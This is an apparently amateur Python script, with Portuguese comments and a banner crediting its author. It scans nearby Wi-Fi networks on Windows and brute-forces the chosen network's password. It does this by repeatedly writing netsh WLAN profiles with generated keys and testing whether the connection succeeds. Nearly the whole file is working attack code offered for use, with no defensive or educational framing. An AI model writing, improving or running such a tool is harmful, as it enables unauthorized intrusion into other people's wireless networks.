import platform,subprocess,sys,xml.etree.ElementTree as ET 
import time 
from string import  printable as __letras__


print ("""
  ______________________________________________________________________________________________________________
  |     ____________________________________________________________________________________________________    | 
  |     |                                                                                                   |   |                                       |     |
  |     |     *******************************    *********************      *****************************   |   |
  |     |     ************************      *    *   **************   *     *******************         *   |   |
  |     |                            *      *    *   *            *   *                       *       *     |   |
  |     |                          *        *    *   *    *   *   *   *                      *       *      |   |
  |     |                       *       *   *    *   *  *       * *   *                     *       *       |   |
  |     |                    *       *      *    *   *  *        **   *                    *      *         |   |
  |     |                    *       *      *    *   *  *       * *   *     ******         *      *         |   |
  |     |                       *      ******    *    *    *  *   *   *     * ?? *         *      *         |   |
  |     |                           *********    **********************     *****           *******         |   |
  |     |___________________________________________________________________________________________________|   |
  |     J0.7                                                                 JOHNY0.7                           |
  |_____________________________________________________________________________________________________________|
create by j77 
       email: johnytesst751@gmail.com
       """)


first_senha,second_senha,last_senha="","",""
def __allInfo__():
     print(f"senha 1 (30%): {first_senha} \nsenha 2 (50%): {second_senha} \n senha 2 (20%): {last_senha} ")

def __run__(arquivo_xml,nome_rede):
     try:
     #     Adiciona o perfil de rede 
         subprocess.run(["netsh", "wlan", "add", "profile", f'filename="{arquivo_xml}"'], shell=True) # Conecta Ã  rede 
         subprocess.run(["netsh", "wlan", "connect", f'name="{nome_rede}"'], shell=True) 
     except Exception as e:
          print(f"Error:{e}")
          subprocess.run(["netsh", "wlan", "delete",'profile', f'name="{nome_rede}"'], shell=True)

def profil_connect(ssid_rede,protocolo_seg,senha):#protocolo_seg como "WPA2PSK" ,"WPA2", "WPA" entre outros 
        try: # Criar a raiz 
              root = ET.Element("WLANProfile", xmlns="http://www.microsoft.com/networking/WLAN/profile/v1") # Sub-elementos 
              name = ET.SubElement(root, "name") 
              name.text = ssid_rede 
              ssid_config = ET.SubElement(root, "SSIDConfig") 
              ssid = ET.SubElement(ssid_config, "SSID") 
              ssid_name = ET.SubElement(ssid, "name") 
              ssid_name.text = ssid_rede 
              connection_type = ET.SubElement(root, "connectionType") 
              connection_type.text = "ESS" 
              connection_mode = ET.SubElement(root, "connectionMode") 
              connection_mode.text = "auto" 
              msm = ET.SubElement(root, "MSM") 
              security = ET.SubElement(msm, "security") 
              auth_encryption = ET.SubElement(security, "authEncryption") 
              authentication = ET.SubElement(auth_encryption, "authentication") 
              authentication.text = protocolo_seg 
              encryption = ET.SubElement(auth_encryption, "encryption") 
              encryption.text = "AES" 
              use_onex = ET.SubElement(auth_encryption, "useOneX") 
              use_onex.text = "false" 
              shared_key = ET.SubElement(security, "sharedKey") 
              key_type = ET.SubElement(shared_key, "keyType")
              key_type.text = "passPhrase" 
              protected = ET.SubElement(shared_key, "protected") 
              protected.text = "false" 
              key_material = ET.SubElement(shared_key, "keyMaterial") 
              key_material.text = senha
              # Criar a arvore e salvar no arquivo 
              tree = ET.ElementTree(root)
              tree.write("wifi_profile_wl.xml", encoding="utf-8", xml_declaration=True)
              # Nome da rede 
              nome_rede = ssid_rede
              arquivo_xml = "wifi_profile_wl.xml"
              print(f"processando..")
              #time.sleep(1.5)
              __run__(arquivo_xml,nome_rede)
        except Exception as e: 
                          print(fr.RED+" "+e) 
                          
def get_name_connection(): 
        resultado= subprocess.check_output(["netsh","wlan","show","interfaces"],shell=True,text=True) 
        for linha in resultado.splitlines():
               if "SSID" in linha and "BSSID" not in linha: 
                    ssid=linha.split(":")[1].strip() 
                    return ssid 

def check_connection(nome_da_rede): 
        rede =get_name_connection() 
        print(rede)
        if rede == nome_da_rede: 
             #print(f"{fr.LIGHTBLUE_EX}conectado a rede: {rede}")
             print(f"conectado a rede: {rede}")
             return 200 
        else: 
             return 20




def connect(ssid,tipo_seg,senha):
     profil_connect(ssid,tipo_seg ,senha)


def rompe(ssid,tipo_seg):
    letras=__letras__
    pws='00000000'
    pwsl = list(pws)
    y=0
    t=0
    num_lim=len(letras) -1
    lim=letras[num_lim]
    pn=7
    seh=""
    p =[0,1,2,3,4,5,6,7]
    u = [0,0,0,0,0,0,0]
    test=True
    x=0
    time.sleep(0)
    print(f"iniciando senha: {seh} tentativas {t}")
    while test:
        #acrescenta letras a senha
        if  True:
            for zero in pwsl:
                if zero !='0':
                    seh+=zero
        connect(ssid,tipo_seg,seh)
        resposta =check_connection(ssid)
        # print(f'{fr.YELLOW}senha: {seh} return: {resposta}')

        #verifica a resposta da rede
        if resposta == 200:
            print(f'loading...')
            #time.sleep(0.6)
            print(f' senha: {seh} tentativas {t}')
            print(f"terminado senha: {seh} tentativas {t}")
            test=False
            break
            
        #criacao de chaves de forca bruta
        #8ª camada
        pwsl[pn] = letras[x]
        print(f'password erro: {pwsl}')
        seh=""
        #7ª camada
        if pwsl[pn] == lim: 
            pwsl[p[6]] = letras[u[6]]
            u[6]+=1
            e6=len(letras)
            if u[6] == e6 :
                u[6] =0   
        #6ª camada
        if pwsl[pn] == lim and pwsl[p[6]] == lim: 
            pwsl[p[5]] = letras[u[5]]
            u[5]+=1
            e5=len(letras)
            if u[5] == e5 :
                u[5] =0
        #5ª camada        
        if pwsl[pn] == lim and pwsl[p[6]] == lim and pwsl[p[5]] == lim: 
            pwsl[p[4]] = letras[u[4]]
            u[4]+=1
            e4=len(letras)
            if u[4] == e4 :
                u[4] =0
        #4ª camada
        if pwsl[pn] == lim and pwsl[p[6]] == lim and pwsl[p[5]] == lim and pwsl[p[4]] == lim: 
            pwsl[p[3]] = letras[u[3]]
            u[3]+=1
            e3=len(letras)
            if u[3] == e3 :
                u[3] =0
        #3ª camada
        if pwsl[pn] == lim and pwsl[p[6]] == lim and pwsl[p[5]] == lim and pwsl[p[4]] == lim and pwsl[p[3]] == lim: 
            pwsl[p[2]] = letras[u[2]]
            u[2]+=1
            e2=len(letras)
            if u[2] == e2 :
                u[2] = 0
        #2ª camada
        if pwsl[pn] == lim and pwsl[p[6]] == lim and pwsl[p[5]] == lim and pwsl[p[4]] == lim and pwsl[p[3]] == lim and pwsl[p[2]] == lim: 
            pwsl[p[1]] = letras[u[1]]
            u[1]+=1  
            e1=len(letras)
            if u[1] == e1 :
                u[1] =0
                
        #1ª camada
        if pwsl[pn] == lim and pwsl[p[6]] == lim and pwsl[p[5]] == lim and pwsl[p[4]] == lim and pwsl[p[3]] == lim and pwsl[p[2]] == lim and pwsl[p[1]] == lim: 
            pwsl[p[0]] = letras[u[0]]
            u[0]+=1 
            e0=len(letras)
            if u[0] == e0 :
                u[0] =0
        
            
        e=len(letras) -1
        if x == e :
            x=0
        
        x+=1
        t+=1


redes_ligadas=[]
protocolos_seg=[] 
def get_networks():
     redes=subprocess.check_output(["netsh","wlan","show","networks"],shell=True,text=True) 
     for rede in redes.splitlines():
           if "SSID" in rede and "Network type" not in rede:
                 ssid=rede.split(":")[1].strip()
                 redes_ligadas.append(ssid) 
           if "Autentica‡Æo" in rede and "Criptografia" not in rede:
                tipo_seg =rede.split(":")[1].strip()
                protocolos_seg.append(tipo_seg)
           elif "Authentication" in rede and "Encryption" not in rede:
                tipo_seg =rede.split(":")[1].strip()
                protocolos_seg.append(tipo_seg)
                

if platform.system().lower() == "windows" or sys.platform.lower() == "win32" : 
     get_networks()
     x,y=0,0
     if len(redes_ligadas) != 0:
        for ssid in redes_ligadas: 
               y+=1
               if protocolos_seg[x] == "WPA2-Personal":
                   #print(f"{fr.LIGHTRED_EX}[+] {y} {fr.LIGHTMAGENTA_EX} Rede: {ssid} {fr.RED} WPA2PSK")
                   print(f"[+] {y} Rede: {ssid} WPA2PSK")
               else: 
                    #print(f"{fr.RED}[+] {y} {fr.LIGHTMAGENTA_EX} Rede: {ssid} {fr.RED}{protocolos_seg[x]}")
                    print(f"[+] {y} Rede: {ssid} {protocolos_seg[x]}")
                    #op1=int(input(f"{fr.GREEN}informe a opcao:{fr.CYAN} "))
               x+=1 
        op1=int(input(f"informe a opcao ' 0 pra sair ':  "))
        if op1==0:
                print(f"Saindo..") 
                print(f"="*12)
                exit()
        op=op1-1
        nome_red=redes_ligadas[op] 
        tiporede=protocolos_seg[op] 
        if tiporede == "WPA2-Personal": 
           rompe(nome_red,"WPA2PSK")
        else: 
           rompe(nome_red,tiporede.upper())
     else: 
             #print(f"{fr.RED}nenhuma rede encotrada")
             #print(f"{fr.GREEN}="*12)
             print(f"nenhuma rede encotrada") 
             print(f"="*12)
              
else:
    print(f"{fr.RED}Erro imcopatiblidade do sistema opeacional")


